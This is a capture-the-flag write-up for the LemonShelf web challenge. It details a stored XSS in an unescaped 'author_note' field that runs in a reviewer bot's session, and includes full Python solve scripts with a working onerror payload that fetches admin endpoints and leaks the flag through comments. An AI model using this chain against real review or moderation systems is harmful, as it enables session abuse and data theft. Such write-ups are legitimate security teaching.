# LemonShelf — fishbaby1011 (500 pts)

**Flag:** `NHNC{T3AG0D_1S_13GAND}`

## Challenge

**Remote:** `http://chal2.teagod.tech:3000/`

> LemonShelf is a novel submission and review platform.
>
> The official novel ***Lemon Tea Doesn't Know He Is Young Master Li*** is currently being serialized.
> After logging in, you can also submit your own works, wait for editors to review them, and check
> replies in the comment section of your work.
>
> Notes:
> - Player submissions will not be publicly displayed.
> - Only the author of the work and admin can view the submitted content.
> - Editorial review may take some time.

No handout files — this is a pure live-service web challenge. The flavor text (an editor/admin bot
that "reviews" submitted manuscripts) is the strongest hint in the challenge: anything an author
submits gets looked at by a privileged account, which is the classic shape of a blind/second-order
XSS-to-admin chain.

## Recon

- `recon_fetch.py` / `workflow_probe.py` walked the public surface: `/`, `/books`, `/books/lemontea`,
  `/login`, `/register` are public; `/submit` redirects to login; `/admin` and bare `/api` 404 for an
  unauthenticated caller.
- Registration (`POST /register` with `username`/`password`) lands the new user on `/my-books`. The
  submission form (`/books/<id>/edit` or the create form) has four fields: `title`, `summary`,
  `author_note`, `content`.
- The client-side app posts comments to `/api/books/<bookId>/comments` and auto-polls the owner's
  pending submission for status changes.
- A rendering probe (put marker HTML in each of the four fields, then GET the book detail page back)
  showed that `summary` and `content` are HTML-escaped on render, but **`author_note` is emitted as
  raw, unescaped HTML** inside `.author-note-self` — a stored-XSS sink.
- The submission only stays in `draft` until the author explicitly calls
  `POST /books/<id>/submit-review`; that is what actually triggers the editor/reviewer bot to load
  the book detail page (and thus execute the payload) — the first attempt against the raw sink
  without this call produced no callback at all, which is what pointed at the review-trigger step.
- Novel-scrape of the official chapters (`scrape_novel.py`, saved under `novel/`) turned up flavor
  Easter eggs (an IP, a base64 `s3://` string, "LGD") but no literal flag — a deliberate red herring,
  not part of the solve path.

## Vulnerability / key insight

This is a **stored XSS → privileged-bot-execution → server-side info-disclosure chase**, a very
common CTF web pattern:

1. **Inconsistent output-encoding across fields.** The app template escapes `summary`/`content` but
   forgets (or deliberately allows, for "author notes/formatting") to escape `author_note`. Any field
   that is rendered as raw HTML anywhere a privileged principal will view it is a stored-XSS primitive
   — even if it's never shown to the public (the README explicitly says player submissions "will not
   be publicly displayed"; the sink only fires for the author *and* the reviewing admin/editor).
2. **A bot with a higher-privileged session views attacker content.** `POST /books/<id>/submit-review`
   queues the book for review; an editor/admin-role bot then loads the book detail page (same-origin,
   authenticated as editor) and the stored `<img onerror=...>` payload executes *in that session*.
   This is the "XSS is a request forgery + session hijack for whoever views the content" lesson: since
   the bot's cookies/session are already same-origin, the payload doesn't need to steal a cookie — it
   can just `fetch()` privileged endpoints directly and exfiltrate their responses.
3. **Escalating recon from inside the XSS callback.** Rather than blind-guessing admin endpoints, the
   payload itself is used as a recon tool: first `fetch('/api/me')` (revealed role `editor` with
   `site_config`/`review_book`/`comment` features and links to `/api/editor/reviews` and
   `/api/editor/config`), then `fetch('/api/editor/config')` (revealed
   `{"siteName":"LemonShelf","reviewMode":"enabled","secretEndpoint":"/api/admin/flag"}`) — i.e. the
   config endpoint itself leaks the path to the flag endpoint. Each stage's result is exfiltrated by
   POSTing it back as a comment on the same book (`/api/books/<id>/comments`), which the *attacker's own
   session* can then read since the attacker owns that book.
4. **Final exfil.** With `secretEndpoint` known, the payload calls `fetch('/api/admin/flag')` and posts
   whatever it gets back as a comment. The attacker's own account then just re-reads the book page to
   pick the flag back out of its own comment thread.

The general lesson: when a sink only executes in a privileged/bot context you can't directly observe,
**turn the XSS into a multi-step oracle** — each payload iteration fetches one more layer of the
target's internal API and echoes it back through any channel the *attacker* already controls (here:
a comment on their own submission, readable by the submission's own author).

## Exploitation

Step by step (see the curated scripts in `writeup/submission/solve/`, taken from the winning
`solve/attempt-codex-01/`):

1. **Register + note the sink.** Log in, submit a book with a marker in each field, GET the book back,
   and diff which fields render escaped vs. raw. `author_note` comes back unescaped.
2. **Confirm the review bot executes it.** Edit book `14`'s `author_note` to
   `<img src=x onerror="...">`, call `POST /books/14/submit-review` to trigger the reviewer bot, then
   poll `GET /books/14` (as the author) waiting for a comment posted by the callback
   (`hardcoded_xss.py`). First pass probed a batch of guessed admin paths
   (`/api/me`, `/admin`, `/review`, ...) and posted back whichever matched `NHNC{...}` or, failing
   that, a raw dump — this is what surfaced `/api/me`'s editor role/links.
3. **Pivot to the leaked config endpoint.** With `/api/me` confirmed, a second payload
   (`editor_config_xss.py`) fetches `/api/me`, `/api/editor/config`, `/api/editor/reviews` from inside
   the bot's session and posts the joined text back. `/api/editor/config`'s JSON body is what reveals
   `secretEndpoint: /api/admin/flag`.
4. **Exfil the flag.** A final payload (`final_flag_xss.py`) fetches `/api/admin/flag` directly and
   posts the response (or the regex-extracted `NHNC{...}` match) back as a comment on book 14.
5. **Read it back.** Since the attacker still owns/is-logged-in as the submitting account, a plain
   authenticated `GET /books/14` shows the posted comment containing the flag
   (`solve_verify_existing.py` — also used as the nonce-gate re-verification script).

```python
# writeup/submission/solve/final_flag_xss.py — the payload that exfiltrates the flag
#!/usr/bin/env python3
import re
import time
from pathlib import Path
from urllib.parse import urljoin

import requests

BASE = "http://chal2.teagod.tech:3000/"
USER = "cx6cd5df0dc54a"
PW = "Pw!4a0bc3cf10cf272f"
BID = "14"
OUT = Path(__file__).with_suffix("").parent / "final_flag_xss_pages"
OUT.mkdir(exist_ok=True)


def save(name, resp):
    (OUT / f"{name}.html").write_text(resp.text, encoding="utf-8", errors="replace")
    print(f"\n=== {name} {resp.status_code} {resp.url} ===")
    flags = re.findall(r"NHNC\{[^}]+\}", resp.text)
    if flags:
        print("FLAGS " + " ".join(flags))
    idx = resp.text.find('<section class="comments"')
    print((resp.text[idx:idx+6000] if idx != -1 else resp.text[:2000]).replace("\n", "\\n"))


def main():
    s = requests.Session()
    s.post(urljoin(BASE, "/login"), data={"username": USER, "password": PW}, timeout=10)
    js = (
        "fetch('/api/admin/flag').then(r=>r.text()).then(t=>{let m=t.match(/NHNC\\{[^}]+\\}/);"
        "fetch('/api/books/14/comments',{method:'POST',headers:{'Content-Type':'application/json'},"
        "body:JSON.stringify({content:m?m[0]:('FLAGRESP:'+t.slice(0,470))})})})"
    )
    payload = f"<img src=x onerror=\"{js}\">"
    data = {
        "title": "Codex final flag xss",
        "summary": "flag callback",
        "author_note": payload,
        "content": "body",
    }
    save("edit", s.post(urljoin(BASE, f"/books/{BID}/edit"), data=data, timeout=10, allow_redirects=True))
    save("submit_review", s.post(urljoin(BASE, f"/books/{BID}/submit-review"), timeout=10, allow_redirects=True))
    for i in range(35):
        r = s.get(urljoin(BASE, f"/books/{BID}"), timeout=10)
        save(f"detail_{i}", r)
        comments = r.text[r.text.find('<section class="comments"'):]
        if "NHNC{" in comments or "FLAGRESP:" in comments:
            return
        time.sleep(3)


if __name__ == "__main__":
    main()
```

```python
# writeup/submission/solve/solve_verify_existing.py — reads the flag back off the persisted comment
#!/usr/bin/env python3
import re
import requests

BASE = "http://chal2.teagod.tech:3000"
USER = "cx6cd5df0dc54a"
PW = "Pw!4a0bc3cf10cf272f"
BID = "14"

s = requests.Session()
r = s.post(BASE + "/login", data={"username": USER, "password": PW}, timeout=10)
r.raise_for_status()
r = s.get(BASE + f"/books/{BID}", timeout=10)
r.raise_for_status()
m = re.search(r"NHNC\{[^}]+\}", r.text)
if not m:
    raise SystemExit("flag not found in live admin comment")
print(m.group(0))
```

(The two earlier reconnaissance payloads, `hardcoded_xss.py` and `editor_config_xss.py`, are the
intermediate steps that discovered the `/api/me` editor role and the `secretEndpoint` leak
respectively — kept alongside for reproducibility since `final_flag_xss.py` alone assumes you
already know the flag lives at `/api/admin/flag`.)

## Flag + lesson

`NHNC{T3AG0D_1S_13GAND}`

It worked because the app escaped most rendered fields but missed one (`author_note`), and that one
field is exactly the field a privileged reviewer bot loads. The lesson generalizes: (1) inconsistent
escaping across "similar-looking" fields is a common real bug, not just a CTF contrivance — audit
*every* user-controlled field independently, don't assume sibling fields share a sanitizer; (2) when
XSS fires in a context you can't directly inspect (a bot's browser, an admin's session), chain the
payload into a multi-round oracle that exfiltrates through a channel you *do* control (here, the
attacker's own comment thread on their own submission) rather than trying to guess the final target
in one shot.
